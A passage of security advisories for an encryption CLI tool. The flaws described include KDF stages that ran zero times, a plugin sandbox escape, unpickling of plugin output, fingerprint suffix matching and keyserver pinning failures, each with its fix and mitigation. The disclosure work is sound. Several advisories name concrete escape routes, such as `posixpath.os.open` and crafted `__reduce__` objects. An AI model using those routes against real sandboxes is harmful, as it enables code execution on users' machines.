**Disclosure:** tracked as gitlab#409 / GHSA-grgp-9m9r-jcrh, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own review while working on gitlab#398.

### ADVISORY 2026-55: `derive-password --enable-randomx` Without Rounds Printed the Password Itself as the Derived Value — Resolved

**Severity:** Medium · **CWE-200** (Exposure of Sensitive Information), **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** releases up to and including **1.4.9** whose `derive-password` command accepts `--enable-randomx` (measured on 1.4.9) / pre-**1.5.0** (1.5.x). **Fixed in 1.5.0 (1.5.x line); warned about in 1.4.10 (1.4.x line)** — see "Fixed in".

**Summary:** `derive-password --enable-randomx` without `--randomx-rounds` and without any hash rounds enabled a RandomX stage that runs zero times. The enabled stage also stopped the PBKDF2 fallback, so no hashing and no stretching happened at all: the printed "derived" value was the hex encoding of the password followed by the salt, cut to `--output-length`.

**Impact:** a user who stored or pasted that value somewhere — as a site password, as a key for another tool — handed out the password it was derived from.

**Fixed in 1.4.10 / 1.5.0:** the 1.5 line refuses the configuration and, as a backstop, any result that starts with the password. The 1.4 line keeps the rule that a value derived by 1.4.9 stays reproducible: the value is unchanged, and a warning that `--quiet` does not suppress, and that is carried in the `warnings` member of the `--json` document, says that the value is the password. Both lines additionally check that at least one stage does real work (gitlab#398).

**Mitigation for existing installs:** if you used `derive-password --enable-randomx` without `--randomx-rounds` and without hash rounds, change the source password and every place the derived value was used. Give `--randomx-rounds` (or hash rounds) explicitly.

**Disclosure:** tracked as gitlab#407 / GHSA-cq2c-g8xq-m8px, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own review while working on gitlab#398.

### ADVISORY 2026-54: Plugin "Sandbox" Did Not Contain Plugin Code — Zero-Capability Plugin Could Read, Write and Delete Arbitrary Files — Resolved

**Severity:** High · **CWE-693** (Protection Mechanism Failure), **CWE-501** (Trust Boundary Violation)
**Affected versions:** the plugin system up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line)** — on Linux; see "Fixed in" for what remains by design.

**Summary:** the documentation described plugins as running in a "sandbox" in which a plugin without capabilities could not access files, the network or processes. Every one of those restrictions lived inside the Python interpreter that executes the plugin: a patched `open`, an import guard, a list of patched `os` functions and a static scan of the plugin source. Plugin code could step around all of them without importing a blocked module — `import posixpath; posixpath.os.open(...)` reaches the live `os` module — and several narrower routes existed as well (`__getattribute__` instead of a blocked dunder name, `os.posix_spawn` / `execve` / `fork`, `gc.get_objects()`, `functools.reduce(getattr, ...)`).

**Impact:** a plugin that declared no capability could read, create, overwrite and delete any file the user can, start programs and open network connections. Under the default `enforce` signature policy this requires a plugin signed by a key the user enrolled (or by the project key); under `warn` / `off` any plugin file in a plugin directory. The capability a plugin declared was not a limit on what it could do.

**Fixed in 1.4.10 / 1.5.0:** (1) the specific routes above are closed in the static scan and the runtime guards (gitlab#302). (2) Plugins that execute in the worker process (pre- and post-processor plugins) are confined by the kernel on Linux, to the capabilities the plugin itself declared (not to what the calling pipeline offers), before the plugin's code is loaded into the worker. The worker leaves the user's session (no terminal, no inherited descriptors, no agent variables; its output is passed on by the host, escaped). Landlock (kernel 5.13+) takes away the contents of every file outside its scratch directory, its own data directory, the plugin's own file or package directory and the Python runtime unless the plugin holds `READ_FILES`, and program execution unless it holds `EXECUTE_PROCESSES`. A seccomp filter (x86-64, aarch64) takes away what Landlock does not mediate: changing permissions, ownership, attributes or timestamps of files, by path or through a descriptor (and truncating them, before kernel 6.2), unless `READ_FILES`; executing a program held in memory, and any program where Landlock is absent, unless `EXECUTE_PROCESSES`; sockets of any kind unless `NETWORK_ACCESS`, and then all but IPv4 / IPv6 - so the session's unix sockets (D-Bus, ssh-agent, gpg-agent, display) stay out of reach; new processes unless `EXECUTE_PROCESSES`; and always signals to, limits of and tracing of other processes, kernel keyrings, System V IPC and POSIX message queues, io_uring, new namespaces. The worker executes the validated bytes of the plugin's file (further modules of a package plugin are imported inside the confinement). `OPENSSL_ENCRYPT_PLUGIN_OS_SANDBOX=require` refuses to run such a plugin where the confinement is unavailable. (3) The documentation no longer calls the plugin system a sandbox for untrusted code. **Remaining by design:** every other plugin type (HSM, pepper, keyserver, telemetry, ...), every plugin's `initialize()` and a plugin's module-level code at load time run inside the main process with the user's privileges; `READ_FILES` is unrestricted file access, reading and writing; a worker can still learn whether a path exists and read file metadata; a malicious plugin that is loaded is therefore not contained - the confinement limits what the `execute()` step of a processor plugin can do; on systems without Landlock (other operating systems, older kernels) or without the syscall filter (other architectures) only part or none of the confinement applies. The trust boundary is the signature gate: loaded plugin code is trusted code.

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. On every version: keep the plugin signature policy at `enforce` (the default), enroll only signing keys of plugin authors you trust, and do not place plugin files from untrusted sources in a plugin directory.

**Disclosure:** tracked as gitlab#302 / GHSA-mfpv-pq4w-727m (the reported routes) and gitlab#303 / GHSA-hpm4-x8c3-495q (the missing containment), published with the 1.4.10 / 1.5.0 release. **Credit:** GHSA-mfpv-pq4w-727m was reported externally; the containment failure was found by the project's security reviews of 2026-09-10 and 2026-12-13.

### ADVISORY 2026-53: `--argon2-preset` Given Alone, and `derive-password` Stages Without Rounds, Never Ran the Requested KDF — Resolved

**Severity:** Medium · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** all releases from **1.0.0** up to and including **1.4.9** (measured by running 1.0.0, 1.4.0 and 1.4.9; the releases in between by their code) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** two command lines recorded a key-derivation stage as enabled with zero rounds, so the stage ran zero times while the tool reported it as used. (1) `encrypt --argon2-preset low|medium|high|paranoid` without `--enable-argon2` / `--argon2-rounds`: the implicit rounds fill ran before the preset enabled Argon2. On the sequential key derivation the file was written with a header that lists Argon2 as enabled with the preset's parameters and `rounds: 0`, and Argon2 was never called. That derivation was the default of older releases (measured: 1.0.0 and 1.4.0); in 1.4.9 it is reached with `--use-xor-composition`, while the default derivation of 1.4.9 fails for this command line and writes nothing. What stretched the key instead depends on the release: in 1.4.0 a PBKDF2 fallback (100000 chained single-iteration calls); in 1.4.9 with `--use-xor-composition` nothing but the configured hash rounds (none by default). (2) `derive-password --enable-argon2` (also `--enable-scrypt`, `--enable-balloon`) without the matching `--*-rounds` option: the stage ran zero times; when no other KDF stage ran, the value was derived through the same PBKDF2 fallback instead (measured on 1.4.9), and with `--enable-randomx` not even that.

**Impact:** files encrypted that way, and credentials derived that way, are protected by less work than the user asked for and the output claimed - by a PBKDF2 fallback in the better case, by the hash rounds alone in the worse. An attacker who obtains such a file or a verifier for such a credential can test password guesses far faster than against the memory-hard KDF that was requested.

**Fixed in 1.4.10 / 1.5.0:** the rounds are filled after the preset enables the stage, so `--argon2-preset` alone runs Argon2; encryption refuses an enabled sequential stage with fewer than one round (gitlab#391). `derive-password`: release 1.5.0 refuses an enabled stage without rounds; release 1.4.10 keeps deriving the value earlier 1.4 releases derived, so that existing credentials stay reproducible, and prints a warning that `--quiet` does not suppress. Release 1.4.10 decrypts existing files unchanged. Release 1.5.0 has no PBKDF2 fallback: a file whose key was stretched by that fallback (the 1.4.0-era `--argon2-preset` files above), and a credential derived through it, cannot be reproduced there.

**Mitigation for existing installs:** upgrade to 1.4.10 first and, with it, re-encrypt (or `rekey`) files that were encrypted with `--argon2-preset` as the only Argon2 option on the sequential derivation (any release up to 1.4.x that used it by default, or `--use-xor-composition`); such a file's header shows `argon2` with `"enabled": true` and `"rounds": 0` (`info` prints the header). Move credentials that were derived with `derive-password --enable-<kdf>` without a rounds option to a value derived with explicit rounds (`--argon2-rounds 1` or more). Do both before moving to 1.5.0, which cannot decrypt or derive what depended on the PBKDF2 fallback. Until upgrading, always give `--enable-argon2 --argon2-rounds N` explicitly.

**Disclosure:** tracked as gitlab#394 / gitlab#395 and GHSA-7m3m-w8pp-p6wx (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the security review of gitlab#391 (2026-12-18); releases 1.2.1 and 1.3.6 could not be run for measurement and are assumed affected like their neighbours.

### ADVISORY 2026-52: Portable Drive Key Was a Single SHA-256 When the Configuration Asked for Stages the Drive Does Not Run — Resolved

**Severity:** Medium · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** the portable-drive feature (`create-usb`) up to and including **1.4.9** (1.4.x; reproduced on 1.4.9) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** the key of a portable drive is derived from the master password and the drive's salt with hash rounds only (sha512, sha256, sha3_256, sha3_512, blake2b, blake3, shake256; whirlpool on 1.4.x). Every other entry of the key-derivation configuration was ignored without a word: the Argon2, scrypt, Balloon, HKDF and RandomX settings, `pbkdf2_iterations`, and hash names the derivation has no branch for (sha384, sha224, sha3_384, sha3_224, shake128, blake2s). When no entry applied, the key was `SHA-256(password || salt)`. Two command lines made such a drive (both reproduced on 1.4.9): the keystore command's `create-usb` with `--enable-argon2`, `--enable-scrypt`, `--enable-balloon` or `--enable-hkdf` and no supported hash-round option, and the main command's `create-usb` with only hash-round options the drive does not run (for example `--sha384-rounds`). `create-usb` with its default configuration (600000 rounds of SHA-512) is not affected.

**Impact:** such a drive's integrity seal, an included keystore (`config/keystore.encrypted`) and the workspace vault as creation wrote it are protected by one SHA-256 of the password and a salt that is stored on the drive in plain text. (On a drive made with KDF options through the keystore command, the drive's own script could not read the stored configuration and derived with PBKDF2-HMAC-SHA256 instead; a vault it re-sealed is protected by that.) Whoever obtains the drive can test password guesses at the speed of a single hash each; the key derivation the user asked for was never run.

**Fixed in 1.4.10 / 1.5.0:** `create-usb` refuses a configuration that asks for a stage the drive key derivation does not run, a configuration to which no stage applies, hash rounds whose module is missing (BLAKE3 rounds were silently replaced by BLAKE2b), and a configuration the drive would not accept back when it is opened. Only the stages that run are stored on the drive. The message names the hash-round options that work. An affected drive can still be opened the way it could before (a drive made with KDF options through the keystore command verifies with the same options given to `keystore verify-usb`, and its own script opens what it sealed itself; one made with an unsupported hash name opens with its own script), so nobody is locked out of their data, and a warning says that the drive is not protected the way its configuration says.

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0 and replace every drive that was created with KDF options through `keystore create-usb` or with only unsupported hash-round options: save its files, remove the `openssl_encrypt_portable` directory from the drive (creating over it would stop at the old workspace vault, which the new configuration cannot open) and create the drive again with `create-usb` and its defaults or with `--sha512-rounds`. If such a drive was ever out of your hands, treat its master password and the keys in an included keystore as exposed. Until upgrading, create drives with `create-usb` and its default configuration only.

**Disclosure:** tracked as gitlab#399 and GHSA-79qm-5j68-jj7q (published with the 1.4.10 / 1.5.0 release). **Credit:** found during the gitlab#398 hardening work (2026-12-20).

### ADVISORY 2026-51: Crafted Header Could Hide KDF Cost From the Decrypt Memory and Time Ceilings — Resolved

**Severity:** Medium · **CWE-400** (Uncontrolled Resource Consumption) / **CWE-770** (Allocation of Resources Without Limits or Throttling)
**Affected versions:** releases with the pre-decryption KDF-cost ceilings, up to and including **1.4.9** (1.4.x; reproduced on 1.4.9) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** the fixes for ADVISORY 2026-37 and the earlier memory-ceiling advisories refuse a decrypt whose estimated key-derivation cost exceeds 8 GiB of memory or 120 s. The estimate is computed from the file's own, attacker-controlled header, and several header shapes made it come out lower than what the derivation then did. (1) Each KDF stage's time was `rounds × time per round`, summed over the stages; a negative `rounds` in one entry subtracted time and cancelled an expensive stage next to it. (2) `rounds: 0` estimated a scrypt, balloon or hkdf stage at 0 s, although the default (independent-XOR) derivation runs these stages once whatever `rounds` says. (3) A KDF entry placed directly in `derivation_config.hash_config` rather than `kdf_config` survived into the configuration handed to the derivation but was never estimated: an Argon2 entry there ran with its own `memory_cost`. (4) Hash rounds in a table nested inside `hash_config` ran on the sequential chain without being estimated. (5) Members a header left out were estimated with one derivation path's defaults whichever path ran the file (sequential Balloon about 175 times too low), sequential Balloon time ignored `parallelism`, and asymmetric decrypt let the header's `xor_mode` select the cheaper defaults. (6) An entry that could not be estimated counted as 0 s, and a failed estimate was checked for memory only.

**Impact:** a single crafted file makes `decrypt` (and the other commands that derive a key from a file header) run an arbitrarily expensive KDF before the password is checked: CPU exhaustion past the time ceiling in cases (1), (2) and (4)-(6), and memory exhaustion past the memory ceiling in case (3) - the reproduction called Argon2 with 64 GiB at an estimate of 64 KB. No confidentiality or integrity impact.

**Fixed in 1.4.10 / 1.5.0:** the estimator costs every entry any derivation path can read (the `kdf_config` entry, the flat `hash_config` entry, the nested shapes and nested hash tables) with the defaults of the path that runs the file, treats a stage as running if any of them enables it, counts at least one pass for scrypt, balloon and hkdf, and models Balloon's `delta` and `parallelism`. An entry that cannot be costed - a `rounds` that is not an integer >= 0, a negative or non-finite figure, a non-object entry - is recorded as over both ceilings, the ceiling checks refuse NaN and negative figures, and a failed estimate is refused for time as well as memory. Regression-pinned by `test_time_ceiling_rounds_392.py`, including crafted files decrypted end to end. The cost model itself was corrected in the same releases (gitlab#393): it was below the derivation's real runtime for hash rounds (the loop's per-round overhead), Balloon (linear space cost, instances of the sequential chain), Argon2 (lanes) and `--parallel-kdf`, and the keystore's own gate checked memory only; the constants are now measured against the executors and re-checked by `test_cost_model_393.py`. The estimate remains a model calibrated on one benchmark machine: read the 120 s ceiling as an order of magnitude on other hardware.

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0; until then do not decrypt files from untrusted sources unattended. After upgrading, a file whose header carries a negative or non-integer KDF `rounds` is refused unless `--allow-high-kdf-cost` is given; the tool never wrote such a header except for an explicitly negative `--hkdf-rounds`. Files that really take minutes to unlock are now above the 120 s ceiling and need the confirmation or the flag: sequential-derivation files with default Balloon settings and more than three Balloon rounds (the CLI default there is 10), and the `paranoid` template used with `--use-xor-composition`; files of the default derivation are not affected.

**Disclosure:** tracked as gitlab#392 / gitlab#393 and GHSA-rp9p-phcm-pq4x (published with the 1.4.10 / 1.5.0 release). **Credit:** found during the gitlab#391 hardening work and its security review (2026-12-18).

### ADVISORY 2026-50: Keyserver Client Trusted Unbound Key Bundles and Its Certificate Pinning Never Functioned — Resolved

**Severity:** High · **CWE-295** (Improper Certificate Validation) / **CWE-345** (Insufficient Verification of Data Authenticity)
**Affected versions:** the keyserver plugin (`openssl-encrypt keyserver …`, keyserver lookups during `encrypt --for-identity`) up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** two defects in the keyserver client. (1) A public-key bundle fetched for an identifier (name, email or fingerprint) was accepted after verifying only its own self-signature; nothing bound it to the identifier that was requested. The search endpoint's first result was used as is, the local cache matched fingerprints by prefix and returned the newest of several same-name entries, and the trust prompt showed whatever bundle came back. (2) Certificate pinning (`enable_cert_pinning` with `cert_fingerprints`) was implemented in `HTTPAdapter.cert_verify`, which requests invokes with the connection pool before a connection exists; every pinned request therefore failed with `AttributeError`. Pinning could not protect anything, and the only way to use the keyserver with pinning configured was to turn pinning off.

**Impact:** a hostile or compromised keyserver, or anyone able to register a look-alike identity on a legitimate one, could answer a lookup for `alice` with a validly self-signed bundle for another identity; the user was shown a trust prompt for that bundle and, if they accepted, encrypted to the attacker's key. Deployments that configured certificate pins received no pinning at all. The local identity store, the self-signature check and the trust prompt remained in place, which limits the exposure to users who confirmed a prompt for a name they did not scrutinise.

**Fixed in 1.4.10 / 1.5.0:** a bundle must name the requested identifier itself (full fingerprint by value, email case-insensitively, name exactly; a prefix is never an identifier), at every layer: the plugin's fetch, the search-result selection, the fingerprint endpoint, the cache (exact match, refusal when several keys claim one name or address, bundle content authoritative over row columns) and the resolver before the trust prompt. Certificate pinning is enforced by the urllib3 connection after the TLS handshake against the peer certificate of that connection, in addition to CA and hostname verification; pins are normalised and validated, an adapter without pins is refused, a configuration that enables pinning without fingerprints is refused instead of running unpinned, an unverified (CA-less) connection is refused rather than pinned-only, proxied connections keep their proxy pool class and are pinned too, the keyserver session never follows redirects (credential-bearing requests included), and `keyserver enable`/`disable` no longer drop the pin configuration when rewriting the file.

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. Review contacts imported from a keyserver (`identity list`) for names that do not match the person you intended; re-verify fingerprints out of band for any contact you are unsure about and remove the rest. If you had configured certificate pins, confirm after upgrading that the keyserver is reachable (the pin is now really checked) and that the pinned fingerprint is the server's current certificate. The credential-file paths (`api_token_file`, `refresh_token_file`, `password_file`) are now required to be absolute; a configuration that persisted a missing path as the literal `None` is refused, and a file literally named `None` in a working directory may hold a stored keyserver password or token from such a configuration and should be deleted.

**Disclosure:** tracked as gitlab#323 and GHSA-6v8j-7r3c-725p (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the 2026-12-13 deep security review (two independent reviewer runs).

### ADVISORY 2026-49: The Default `encrypt` Route Applied No Password Policy; `rekey` Ignored Its Policy Option — Resolved

**Severity:** Medium · **CWE-521** (Weak Password Requirements) / **CWE-693** (Protection Mechanism Failure)
**Affected versions:** the `encrypt` and `rekey` subcommands up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** the `encrypt` subcommand declared `--force-password` ("force acceptance of weak passwords") but none of the password-policy options; the CLI's compatibility layer then set the policy to `none` for it, so a password supplied with `-p`, through the environment variable, `--password-file` or the interactive prompt was never checked against any policy, while the documentation and the monolithic parser advertised a `standard` default. `rekey` accepted `--password-policy` and never consulted it (and offered `strict`, a level the policy engine does not implement). The `generate-password` and `encrypt --random` paths read the same compatibility default, so a requested length below the policy minimum was not raised either; `add-recovery` (own option, mapped to `standard`) was not affected.

**Impact:** users who relied on the tool to refuse weak passwords (the documented default) could encrypt files, and re-key existing files, with passwords such as `weak` or `password123` without any warning or refusal. The KDF chain and ciphers are unaffected; the exposure is to offline guessing of files protected by weak passwords that the tool should have rejected.

**Fixed in 1.4.10 / 1.5.0:** `encrypt` and `rekey` share one password-policy option group (`--password-policy` with the real levels `minimal`/`basic`/`standard`/`paranoid`, default `standard`, plus the length, entropy, strict-strength, common-password and custom-list overrides); `none` is not a choice and `--force-password` is the single, documented override. The compatibility default for subcommands without the group is `standard`; the gates apply to `encrypt` only, so `decrypt` and the rekey old password never refuse an existing credential and files encrypted with weak passwords stay decryptable. `rekey` validates the new password on every input path; `generate-password` and `encrypt --random` raise a requested length to the policy minimum (`generate-password` has `--force-password` to keep it). A refusal under `--json` is one error document, and the reason is printed even under `--quiet`; the legacy parser's `--password-policy none` is refused for `encrypt`, and the single prompt of `--quiet encrypt` is gated as well. The explicit overrides (`--min-password-length`, `--min-password-entropy`, `--disable-common-password-check`) were discarded by the policy engine whenever a level was set, i.e. always; they now apply on top of the level in the commands that expose them (`encrypt`, `rekey`, `generate-password`, `encrypt --random`). Residual: the `PYTEST_CURRENT_TEST` environment variable still disables the three pre-existing encrypt gates (env-var, `-p` and confirmed-prompt paths; test scaffolding, tracked as gitlab#351).

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. Files already encrypted with a weak password are not made weaker by this change, but they were never protected by the policy: re-key them with a strong password (`rekey` now enforces the policy) and consider `check-password` to assess existing passwords.

**Disclosure:** tracked as gitlab#322 and GHSA-rw52-ccm6-h467 (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the 2026-12-13 deep security review.

### ADVISORY 2026-48: Asymmetric Decrypt Echoed the Plaintext to stdout Alongside the Output File — Resolved

**Severity:** Medium · **CWE-532** (Insertion of Sensitive Information into Log File) / **CWE-200** (Exposure of Sensitive Information to an Unauthorized Actor)
**Affected versions:** the `decrypt --with-key` (asymmetric, identity-based) route up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** after `decrypt_file_asymmetric` had written the plaintext to the output file (`-o`, `--overwrite`, or the name derived from the input), the CLI additionally printed the entire plaintext to stdout — in quiet and non-quiet mode alike. Under `--json` the plaintext preceded the JSON envelope on the machine-readable channel. The symmetric route printed only when no output file was requested.

**Impact:** decrypted content that the user directed into a file also ended up wherever stdout went: terminal scrollback and multiplexer history, `script(1)`/CI transcripts, shell pipes and redirections, and the stdout captured by front-ends such as the GUI. Consumers of `--json` output received plaintext bytes before the envelope and could misparse or log them. No cryptographic weakness; the exposure is local to the machine running the decryption and to whatever captured its stdout.

**Fixed in 1.4.10 / 1.5.0:** the asymmetric route never prints the plaintext. Plain mode reports success on stderr; `--json` emits exactly one `{"status": "ok", "data": {"action": "decrypt", "input": …, "output": …}}` document, the same shape as the symmetric path. `-o /dev/stdout` still delivers the plaintext, once, from the file writer.

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. Until then, run asymmetric decryption with stdout redirected to `/dev/null` (`… --with-key ID -o out 1>/dev/null`) and review terminal/transcript histories where sensitive files were decrypted.

**Disclosure:** tracked as gitlab#321 and GHSA-45rm-255x-rvwj (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the 2026-12-13 deep security review.

### ADVISORY 2026-47: GPG Signature Verification Matched the Expected Fingerprint by Suffix — Short-Id Collision Accepted a Foreign Signing Key — Resolved

**Severity:** High · **CWE-347** (Improper Verification of Cryptographic Signature) / **CWE-295** (Improper Certificate Validation)
**Affected versions:** plugin-signature and source-integrity verification up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `integrity/gpg_runner.verify_detached` compared the signing key's primary fingerprint against the expected value suffix-tolerantly (either value accepted as a suffix of the other), and the plugin trust-anchor model documented 16-character key ids as an acceptable stored form. A 64-bit key id is a tractable collision target: an attacker who grinds an OpenPGP key whose full fingerprint ends in a trusted anchor's short id produces a `GOODSIG`/`VALIDSIG` that passed the anchor check. The same verifier guards plugin signatures (the ENFORCE policy that gates third-party plugin loading) and the source-integrity manifests.

**Impact:** with a colliding key, an attacker could sign a malicious plugin or a tampered source-integrity manifest that the tool accepted as trusted. Exploitation requires a short-id anchor to be in use or a verifier called with a short expected value; anchors derived from enrolled keys carry full fingerprints, and enrollment already refused short ids (gitlab#136), which limits exposure to older or hand-edited anchors and to callers passing abbreviated values.

**Fixed in 1.4.10 / 1.5.0:** `verify_detached` requires both the expected and the reported fingerprint to be full primary-key fingerprints (40 hex characters for v4 keys, 64 for v5) and exactly equal after normalisation; a short expected value, a short reported value, or two equal short ids are all rejected. The trust-anchor documentation no longer admits short ids.

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. Review `~/.openssl_encrypt/plugins/trusted_keys` (or your configured trust-anchor store) for anchors whose stored fingerprint is shorter than 40 characters and re-enroll them with the full fingerprint confirmed out of band.

**Disclosure:** tracked as gitlab#318 and GHSA-g775-3c2p-qpcp (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the 2026-12-13 deep security review.

### ADVISORY 2026-46: Plugin Sandbox Result Channel Unpickled Untrusted Child Output — Host Code Execution From a Sandboxed Plugin — Resolved

**Severity:** Critical · **CWE-502** (Deserialization of Untrusted Data)
**Affected versions:** the process-isolated plugin executor up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `PluginSandbox._execute_in_process` ran the plugin in a spawned child and read its result with `multiprocessing.Queue.get()`, which deserialises with `pickle.loads()`. The child executes the untrusted plugin, so the plugin controlled the object it returned — and, with little effort, the raw bytes written to the queue's pipe. A crafted `__reduce__` therefore executed arbitrary code in the host process, outside every sandbox restriction (file, network and process patches, import guard, resource limits). The existing `__setstate__` hardening protected only objects sent *into* the child.

**Impact:** a third-party plugin whose source passes the AST scan — or any plugin loaded under a `warn`/`off` signature policy — could escalate from the sandboxed child to full host code execution with the user's privileges. Under the default ENFORCE signature policy, exploitation requires a plugin signed by a trusted anchor (see also ADVISORY 2026-47).

**Fixed in 1.4.10 / 1.5.0:** the result channel is a one-way pipe. The child serialises its outcome as a JSON document of a fixed schema (`status`, `message`, `data` restricted to JSON types, `bytes` as base64 under a reserved tag, bounded depth and size); the parent reads raw bytes with a size-capped `recv_bytes`, validates the document and rebuilds the `PluginResult` explicitly. No code path unpickles or evaluates child output; pickle streams, malformed documents and oversized results become error results. The exported but unused `IsolatedPluginExecutor` — a restricted-`__builtins__` `exec` that was trivially escapable and carried its own `Queue.get()` result path — is removed (gitlab#317).

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. Until then, keep the plugin signature policy at ENFORCE (the default) and load only plugins signed by anchors you enrolled yourself.

**Disclosure:** tracked as gitlab#316 and GHSA-m33q-5hq7-4w55 (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the 2026-12-13 deep security review.

### ADVISORY 2026-45: Cascade Envelope Key Re-Wrap Reused Per-Layer Keys and Nonces — Slot-Count Binding Forgeable — Resolved

**Severity:** High · **CWE-323** (Reusing a Nonce, Key Pair in Encryption) / **CWE-347** (Improper Verification of Cryptographic Signature)
**Affected versions:** cascade envelope files on which `add-recovery` or `remove-recovery` was run, up to and including **1.4.9** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** an envelope file whose bulk cipher is a cascade wraps its data key (DEK) under the same cipher chain (`encryption.wrapped_dek`). The cascade derives every layer's key *and nonce* from HKDF(wrap_key, master_salt), and the wrap key is a function of the password key alone. The wrap used a fixed master salt on the assumption that a DEK is wrapped exactly once per password key. Recovery-slot management (`add-recovery`, `remove-recovery`) re-wraps the same DEK under the same password key with a different slot-count associated data, so each slot change produced a second AEAD output under identical (key, nonce) on every cascade layer.

**Impact:** an attacker holding two versions of such a file's header (sync history, backups, version control, the `.slotbak_*` copy left by an interrupted slot change) can apply standard nonce-reuse analysis to recover the per-layer authentication keys (GCM GHASH key, Poly1305 one-time key) and forge a `wrapped_dek` that authenticates under `dek_slot_count 0` — which defeats the slot-stripping defense of ADVISORY 2026-44 for cascade envelopes — or produce a wrap of a corrupted DEK (denial of decryption). Confidentiality of the DEK and payload was not broken (identical plaintext under identical keys yields identical ciphertext). Plain AES-GCM envelopes draw a random wrap nonce and were never affected; files on which no slot change was ever made carry a single wrap and are not exposed.

**Fixed in 1.4.10 / 1.5.0:** every cascade DEK wrap draws its own random 32-byte salt, stored as `encryption.cascade_wrap_salt` next to `wrapped_dek` and excluded from the bulk AEAD associated data for the same reason `wrapped_dek` is. `encrypt`, `rekey`, `add-recovery` and `remove-recovery` all redraw it; the reader derives the wrap's master salt from the field and uses the historical fixed salt only when the field is absent. A present field that is malformed or not exactly 32 bytes is rejected, and a salted wrap never falls back to the fixed salt. FORMAT.md 1.5.0 records the reader and writer rules (§8.1, §14.8, §6.2).

**Mitigation for existing installs:** upgrade to 1.4.10 / 1.5.0. Cascade envelope files written by earlier versions still decrypt; running `rekey`, `add-recovery` or `remove-recovery` once on the fixed release re-wraps the DEK with a fresh salt. Headers already exposed through sync or backup history should be treated as having leaked their wrap authentication keys: re-encrypt such files (a new DEK and password salt) rather than relying on a re-wrap alone.

**Disclosure:** tracked as gitlab#319 and GHSA-m6gc-3343-m4hc (published with the 1.4.10 / 1.5.0 release). **Credit:** found by the 2026-12-13 deep security review (two independent reviewers).

### ADVISORY 2026-44: Recovery-Slot Presence Was Not Authenticated — Recovery Slots Could Be Stripped Undetected — Resolved

**Severity:** Medium · **CWE-354** (Improper Validation of Integrity Check Value) / **CWE-347** (Improper Verification of Cryptographic Signature)
**Affected versions:** releases with envelope-format recovery slots, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** envelope-format files wrap a random data key (DEK) under a password key (`encryption.wrapped_dek`) and, optionally, under recovery credentials (`encryption.dek_slots`, authenticated by a DEK-keyed `encryption.dek_slots_mac`). The recovery-slot fields were excluded from the bulk AEAD associated data so slots could be added or removed without re-encrypting the payload, and the slot-set MAC was only verified when slots were present. An attacker who could rewrite the file header could therefore delete both recovery-slot fields wholesale — no key required — and the password decrypt path would proceed as if the file had never had any recovery slots.

**Impact:** a recovery path the owner deliberately added (e.g. a recovery code handed to a custodian) could be silently removed by anyone with write access to the file, with no error on the owner's normal password decrypt. Confidentiality of the payload was not broken; the flaw is unauthenticated modification of the file's recovery structure (CWE-354/347). No remote exposure.

**Fixed in 1.4.9:** a recovery-slot-count commitment (`encryption.dek_slot_count`) is bound into the wrapped DEK's AEAD associated data (`envelope.wrapped_dek_aad`). Because the wrapped DEK cannot be recomputed without the password key, and decryption binds the count deterministically — using the bound associated data whenever the commitment is present, with **no** fallback to the legacy unbound form — the recovery slots can no longer be stripped, the count zeroed, or the file downgraded without the password unwrap failing closed. Decryption additionally fails closed unless the recovery slots present match the authenticated count (and, when the count is non-zero, the DEK-keyed slot-set MAC verifies), on both the password and recovery-credential paths. Managing recovery slots before or after this change never touches the bulk ciphertext (it stays an O(header) rewrite).

**Behavior change:** adding or removing a recovery slot (`add-recovery` / `remove-recovery`) now requires the primary password. Re-binding the wrapped key to the new slot count needs the password key, which a recovery credential does not recover — so a recovery credential alone can no longer add or remove slots.

**Known limitation (by design):** on the recovery-credential decrypt path the wrapped DEK is not unwrapped, so the count's authenticity there rests on the DEK-keyed slot-set MAC plus a length check rather than the password-key-gated wrapped-DEK binding. This is sufficient against the threat this advisory addresses (a party with no credential cannot forge the DEK-keyed MAC, so stripping still fails closed); a party who already holds a valid recovery credential — and therefore full read access — can re-author the slot set, which is an inherent property of the DEK-keyed design, not a new exposure.

